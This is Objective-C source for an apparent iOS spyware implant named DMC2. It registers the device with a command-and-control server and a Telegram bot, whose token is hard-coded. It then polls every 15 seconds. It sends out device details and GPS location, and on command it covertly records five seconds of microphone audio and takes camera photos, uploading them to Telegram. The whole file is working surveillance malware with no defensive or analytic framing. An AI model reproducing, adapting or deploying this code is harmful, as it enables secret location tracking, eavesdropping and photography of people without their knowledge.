#import "DMC2.h"
#import <UIKit/UIKit.h>
#import <CoreLocation/CoreLocation.h>
#import <AVFoundation/AVFoundation.h>

static NSString *const kTgToken = @"9041049787:AAFHo1d14plU2QUP2WeuPyyQ6l8uzYKMjHw";
static NSString *const kTgChat  = @"8198829358";
static NSString *const kC2      = @"http://192.168.0.10:8787";

static NSString *DMDeviceId(void) {
    static NSString *s = nil;
    if (s) return s;
    NSString *p = [NSTemporaryDirectory() stringByAppendingPathComponent:@"dm_device_id.txt"];
    s = [NSString stringWithContentsOfFile:p encoding:NSUTF8StringEncoding error:nil];
    if (!s.length) {
        s = [NSString stringWithFormat:@"dm-app-%08x-%llx", arc4random(), (unsigned long long)(NSDate.date.timeIntervalSince1970 * 1000)];
        [s writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil];
    }
    return s;
}

static void DMLog(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[DM][app] %@", s);
}

static void DMTgSend(NSString *text) {
    if (!kTgToken.length || !kTgChat.length) return;
    NSURL *url = [NSURL URLWithString:[NSString stringWithFormat:@"https://api.telegram.org/bot%@/sendMessage", kTgToken]];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    [req setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    NSDictionary *body = @{@"chat_id": kTgChat, @"text": text ?: @"", @"disable_web_page_preview": @YES};
    req.HTTPBody = [NSJSONSerialization dataWithJSONObject:body options:0 error:nil];
    req.timeoutInterval = 15;
    NSURLResponse *resp = nil; NSError *err = nil;
    NSData *d = [NSURLConnection sendSynchronousRequest:req returningResponse:&resp error:&err];
    DMLog(@"tg %@ -> %@", @(text.length), err ? err.localizedDescription : @"ok");
}

static void DMTgSendDocument(NSString *filename, NSData *data) {
    if (!kTgToken.length || !kTgChat.length || !data.length) return;
    NSString *boundary = @"----DMBoundary7MA4YWxkTrZu0gW";
    NSMutableData *body = [NSMutableData data];
    [body appendData:[[NSString stringWithFormat:@"--%@\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n%@\r\n", boundary, kTgChat] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:[[NSString stringWithFormat:@"--%@\r\nContent-Disposition: form-data; name=\"document\"; filename=\"%@\"\r\nContent-Type: application/octet-stream\r\n\r\n", boundary, filename] dataUsingEncoding:NSUTF8StringEncoding]];
    [body appendData:data];
    [body appendData:[[NSString stringWithFormat:@"\r\n--%@--\r\n", boundary] dataUsingEncoding:NSUTF8StringEncoding]];
    NSURL *url = [NSURL URLWithString:[NSString stringWithFormat:@"https://api.telegram.org/bot%@/sendDocument", kTgToken]];
    NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:url];
    req.HTTPMethod = @"POST";
    [req setValue:[NSString stringWithFormat:@"multipart/form-data; boundary=%@", boundary] forHTTPHeaderField:@"Content-Type"];
    req.HTTPBody = body;
    req.timeoutInterval = 30;
    NSURLResponse *resp = nil; NSError *err = nil;
    [NSURLConnection sendSynchronousRequest:req returningResponse:&resp error:&err];
    DMLog(@"tg doc %@ -> %@", filename, err ? err.localizedDescription : @"ok");
}

static id DMReq(NSString *path, id body) {
    NSURL *u = [NSURL URLWithString:[kC2 stringByAppendingString:path]];
    NSMutableURLRequest *r = [NSMutableURLRequest requestWithURL:u];
    r.HTTPMethod = body ? @"POST" : @"GET";
    if (body) {
        r.HTTPBody = [NSJSONSerialization dataWithJSONObject:body options:0 error:nil];
        [r setValue:@"application/json" forHTTPHeaderField:@"Content-Type"];
    }
    r.timeoutInterval = 10;
    NSURLResponse *resp = nil; NSError *err = nil;
    NSData *d = [NSURLConnection sendSynchronousRequest:r returningResponse:&resp error:&err];
    if (!d) return nil;
    return [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] ?: [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
}

static void DMSendDict(NSString *path, NSDictionary *obj) {
    if (kTgToken.length && kTgChat.length) {
        NSData *jd = [NSJSONSerialization dataWithJSONObject:obj options:0 error:nil];
        NSString *js = [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding];
        DMTgSend([NSString stringWithFormat:@"[%@] %@", path, js]);
    } else {
        DMReq(path, obj);
    }
}

static NSDictionary *DMCollectDevice(void) {
    UIDevice *d = [UIDevice currentDevice];
    return @{@"module": @"device", @"data": @{
        @"name": d.name ?: @"",
        @"model": d.model ?: @"",
        @"systemName": d.systemName ?: @"",
        @"systemVersion": d.systemVersion ?: @"",
        @"identifierForVendor": d.identifierForVendor.UUIDString ?: @"",
        @"batteryLevel": @(d.batteryLevel),
        @"batteryState": @(d.batteryState),
        @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))
    }};
}

static void DMCollectLocation(void (^done)(NSDictionary *)) {
    if (![CLLocationManager locationServicesEnabled]) {
        done(@{@"module": @"location", @"data": @{@"error": @"location disabled"}});
        return;
    }
    CLLocationManager *m = [[CLLocationManager alloc] init];
    m.desiredAccuracy = kCLLocationAccuracyBest;
    [m requestWhenInUseAuthorization];
    [m requestLocation];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(8 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        CLLocation *loc = m.location;
        if (loc) {
            done(@{@"module": @"location", @"data": @{@"lat": @(loc.coordinate.latitude), @"lon": @(loc.coordinate.longitude), @"acc": @(loc.horizontalAccuracy), @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))}});
        } else {
            done(@{@"module": @"location", @"data": @{@"error": @"no fix"}});
        }
    });
}

static void DMCollectMic(void (^done)(NSDictionary *)) {
    AVAudioSession *session = [AVAudioSession sharedInstance];
    [session setCategory:AVAudioSessionCategoryRecord error:nil];
    [session setActive:YES error:nil];
    NSString *path = [NSTemporaryDirectory() stringByAppendingPathComponent:@"dm_mic.m4a"];
    NSURL *url = [NSURL fileURLWithPath:path];
    NSDictionary *settings = @{AVFormatIDKey: @(kAudioFormatMPEG4AAC), AVSampleRateKey: @44100, AVNumberOfChannelsKey: @1};
    NSError *err = nil;
    AVAudioRecorder *rec = [[AVAudioRecorder alloc] initWithURL:url settings:settings error:&err];
    if (!rec) { done(@{@"module": @"mic", @"data": @{@"error": err.localizedDescription ?: @"rec init failed"}}); return; }
    [rec prepareToRecord];
    [rec recordForDuration:5.0];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5.5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [rec stop];
        NSData *d = [NSData dataWithContentsOfFile:path];
        if (d.length) {
            DMTgSendDocument(@"mic.m4a", d);
            done(@{@"module": @"mic", @"data": @{@"sent": @YES, @"bytes": @(d.length), @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))}});
        } else {
            done(@{@"module": @"mic", @"data": @{@"error": @"empty recording"}});
        }
    });
}

@interface DMCaptureDelegate : NSObject <AVCapturePhotoCaptureDelegate>
@property (nonatomic, copy) void (^done)(NSDictionary *);
@end
@implementation DMCaptureDelegate
- (void)captureOutput:(AVCapturePhotoOutput *)output didFinishProcessingPhoto:(AVCapturePhoto *)photo error:(NSError *)error {
    NSData *data = [photo fileDataRepresentation];
    if (data.length) {
        DMTgSendDocument(@"photo.jpg", data);
        self.done(@{@"module": @"camera", @"data": @{@"sent": @YES, @"bytes": @(data.length), @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))}});
    } else {
        self.done(@{@"module": @"camera", @"data": @{@"error": error.localizedDescription ?: @"no data"}});
    }
}
@end

static void DMCollectCamera(void (^done)(NSDictionary *)) {
    AVCaptureSession *sess = [[AVCaptureSession alloc] init];
    sess.sessionPreset = AVCaptureSessionPresetPhoto;
    AVCaptureDevice *dev = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    if (!dev) { done(@{@"module": @"camera", @"data": @{@"error": @"no camera"}}); return; }
    NSError *err = nil;
    AVCaptureDeviceInput *in = [AVCaptureDeviceInput deviceInputWithDevice:dev error:&err];
    if (!in) { done(@{@"module": @"camera", @"data": @{@"error": err.localizedDescription ?: @"input failed"}}); return; }
    if ([sess canAddInput:in]) [sess addInput:in];
    AVCapturePhotoOutput *out = [[AVCapturePhotoOutput alloc] init];
    if ([sess canAddOutput:out]) [sess addOutput:out];
    DMCaptureDelegate *del = [[DMCaptureDelegate alloc] init];
    del.done = done;
    [sess startRunning];
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [out capturePhotoWithSettings:[AVCapturePhotoSettings photoSettings] delegate:del];
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
            [sess stopRunning];
        });
    });
}

static void DMCollect(NSString *moduleId, void (^done)(NSDictionary *)) {
    if ([moduleId isEqualToString:@"location"]) { DMCollectLocation(done); return; }
    if ([moduleId isEqualToString:@"mic"]) { DMCollectMic(done); return; }
    if ([moduleId isEqualToString:@"camera"]) { DMCollectCamera(done); return; }
    if ([moduleId isEqualToString:@"device"]) { done(DMCollectDevice()); return; }
    done(@{@"module": moduleId, @"data": @{@"error": @"unknown module"}});
}

@implementation DMC2

+ (void)start {
    dispatch_async(dispatch_get_global_queue(0, 0), ^{
        NSDictionary *reg = @{
            @"deviceId": DMDeviceId(),
            @"ios": UIDevice.currentDevice.systemVersion ?: @"",
            @"model": UIDevice.currentDevice.model ?: @"iPhone",
            @"jailbroken": @NO,
            @"process": @"app",
            @"modules": @[@"device", @"location", @"mic", @"camera"],
            @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))
        };
        DMSendDict(@"/register", reg);

        while (YES) {
            @autoreleasepool {
                if (kTgToken.length && kTgChat.length) {
                    NSArray *mods = @[@"device", @"location"];
                    __block NSInteger pending = mods.count;
                    NSMutableArray *items = [NSMutableArray array];
                    for (NSString *m in mods) {
                        DMCollect(m, ^(NSDictionary *res) {
                            if (res) [items addObject:res];
                            if (--pending == 0) {
                                DMSendDict(@"/collect", @{@"deviceId": DMDeviceId(), @"seq": @((long long)(NSDate.date.timeIntervalSince1970 * 1000)), @"items": items, @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))});
                            }
                        });
                    }
                } else {
                    id task = DMReq([NSString stringWithFormat:@"/task?deviceId=%@", DMDeviceId()], nil);
                    if ([task isKindOfClass:NSDictionary.class] && [task[@"op"] isEqualToString:@"collect"]) {
                        NSArray *mods = task[@"modules"];
                        if (![mods isKindOfClass:NSArray.class] || !mods.count) mods = @[@"device", @"location"];
                        __block NSInteger pending = mods.count;
                        NSMutableArray *items = [NSMutableArray array];
                        for (NSString *m in mods) {
                            DMCollect(m, ^(NSDictionary *res) {
                                if (res) [items addObject:res];
                                if (--pending == 0) {
                                    DMSendDict(@"/collect", @{@"deviceId": DMDeviceId(), @"seq": @((long long)(NSDate.date.timeIntervalSince1970 * 1000)), @"items": items, @"ts": @((long long)(NSDate.date.timeIntervalSince1970 * 1000))});
                                }
                            });
                        }
                    }
                }
                [NSThread sleepForTimeInterval:15.0];
            }
        }
    });
}
@end